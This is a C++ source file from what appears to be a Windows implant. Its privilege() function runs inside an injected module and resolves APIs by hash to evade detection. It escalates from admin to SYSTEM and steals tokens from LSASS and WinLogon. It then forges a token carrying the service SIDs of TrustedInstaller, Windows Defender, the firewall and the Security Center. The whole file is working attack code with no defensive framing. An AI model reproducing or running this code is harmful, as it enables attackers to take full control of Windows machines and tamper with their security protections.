#include "pch.h"
#include "privilege.h"
#include "token_utils.h"
#include "system_token.h"
#include "ti_token.h"
#include "token_stealer.h"
#include "token_forge.h"
#include <vector>
#include <string>
#include <iostream>

#include "api_resolver.h"

namespace {

const std::vector<std::wstring> targetServices = {
        L"NT SERVICE\\TrustedInstaller",
        L"NT SERVICE\\WinDefend",
        L"NT SERVICE\\WdNisSvc",
        L"NT SERVICE\\SecurityHealthService",
        L"NT SERVICE\\mpssvc",
        L"NT SERVICE\\wscsvc",
        L"NT SERVICE\\BFE"
};

} // namespace

HANDLE privilege() {
    const auto impersonateLoggedOnUser =
        rpc::api::Resolve<decltype(&ImpersonateLoggedOnUser)>(
            rpc::api::H_ImpersonateLoggedOnUser);
    const auto revertToSelf =
        rpc::api::Resolve<decltype(&RevertToSelf)>(rpc::api::H_RevertToSelf);
    const auto closeHandle =
        rpc::api::Resolve<decltype(&CloseHandle)>(rpc::api::H_CloseHandle);
    const auto openProcessToken =
        rpc::api::Resolve<decltype(&OpenProcessToken)>(
            rpc::api::H_OpenProcessToken);
    const auto getCurrentProcess =
        rpc::api::Resolve<decltype(&GetCurrentProcess)>(
            rpc::api::H_GetCurrentProcess);
    const auto localFree =
        rpc::api::Resolve<decltype(&LocalFree)>(rpc::api::H_LocalFree);
    if (impersonateLoggedOnUser == nullptr ||
        revertToSelf == nullptr ||
        closeHandle == nullptr ||
        openProcessToken == nullptr ||
        getCurrentProcess == nullptr ||
        localFree == nullptr) {
        return NULL;
    }

    // 1. Check elevation. The loader may intentionally run with the user's
    // normal token on Windows 11. Do not pop UAC from inside the injected
    // module; the caller falls back to a shell created with the current token.
    if (!IsRunAsAdmin()) {
        return NULL;
    }

    // 2. Enable SeDebugPrivilege.
    if (!EnableDebugPrivilege()) {
        return NULL;
    }

    // 3. Admin -> SYSTEM (duplicating existing SYSTEM token).
    HANDLE hSystemToken = GetSystemTokenViaBruteForce();
    if (!hSystemToken) {
        return NULL;
    }

    if (!impersonateLoggedOnUser(hSystemToken)) {
        closeHandle(hSystemToken);
        return NULL;
    }

    // 4. Use the TrustedInstaller token as the System integrity source.
    HANDLE hTIToken = GetTrustedInstallerToken();
    if (!hTIToken) {
        revertToSelf();
        closeHandle(hSystemToken);
        return NULL;
    }

    std::vector<BYTE> trustedInstallerIntegrityBuffer;
    PSID trustedInstallerIntegritySid = nullptr;
    if (!GetTokenIntegritySid(
            hTIToken,
            trustedInstallerIntegrityBuffer,
            &trustedInstallerIntegritySid) ||
        !IsSystemIntegritySid(trustedInstallerIntegritySid)) {
        revertToSelf();
        closeHandle(hTIToken);
        closeHandle(hSystemToken);
        return NULL;
    }

    // 5. Scan and steal high-privilege tokens (LSASS/WinLogon) with SeCreateTokenPrivilege.
    std::vector<HANDLE> stolenTokens = ScanAndStealTokens();
    if (stolenTokens.empty()) {
        revertToSelf();
        closeHandle(hTIToken);
        closeHandle(hSystemToken);
        return NULL;
    }

    // Impersonate a token with SeCreateTokenPrivilege to perform NtCreateToken.
    if (!impersonateLoggedOnUser(stolenTokens.back())) {
        for (HANDLE h : stolenTokens) {
            closeHandle(h);
        }
        revertToSelf();
        closeHandle(hTIToken);
        closeHandle(hSystemToken);
        return NULL;
    }

    // 6. Resolve SIDs for target services.
    std::vector<PSID> injectedSIDs;
    for (const auto& svc : targetServices) {
        PSID pSid = GetSidForService(svc);
        if (pSid) {
            injectedSIDs.push_back(pSid);
        }
    }

    // 7. Forge the token with target service SIDs injected.
    HANDLE hCurrentToken = NULL;
    openProcessToken(getCurrentProcess(), TOKEN_ALL_ACCESS, &hCurrentToken);

    HANDLE hForgedToken = ForgeSystemToken(
        hCurrentToken,
        injectedSIDs,
        trustedInstallerIntegritySid);

    if (hCurrentToken) {
        closeHandle(hCurrentToken);
    }

    // 8. Cleanup.
    for (PSID pSid : injectedSIDs) {
        localFree(pSid);
    }

    for (HANDLE h : stolenTokens) {
        closeHandle(h);
    }

    closeHandle(hTIToken);
    closeHandle(hSystemToken);

    if (!hForgedToken) {
        revertToSelf();
        return NULL;
    }

    // Impersonate the newly forged token.
    if (!impersonateLoggedOnUser(hForgedToken)) {
        closeHandle(hForgedToken);
        revertToSelf();
        return NULL;
    }

    return hForgedToken;
}
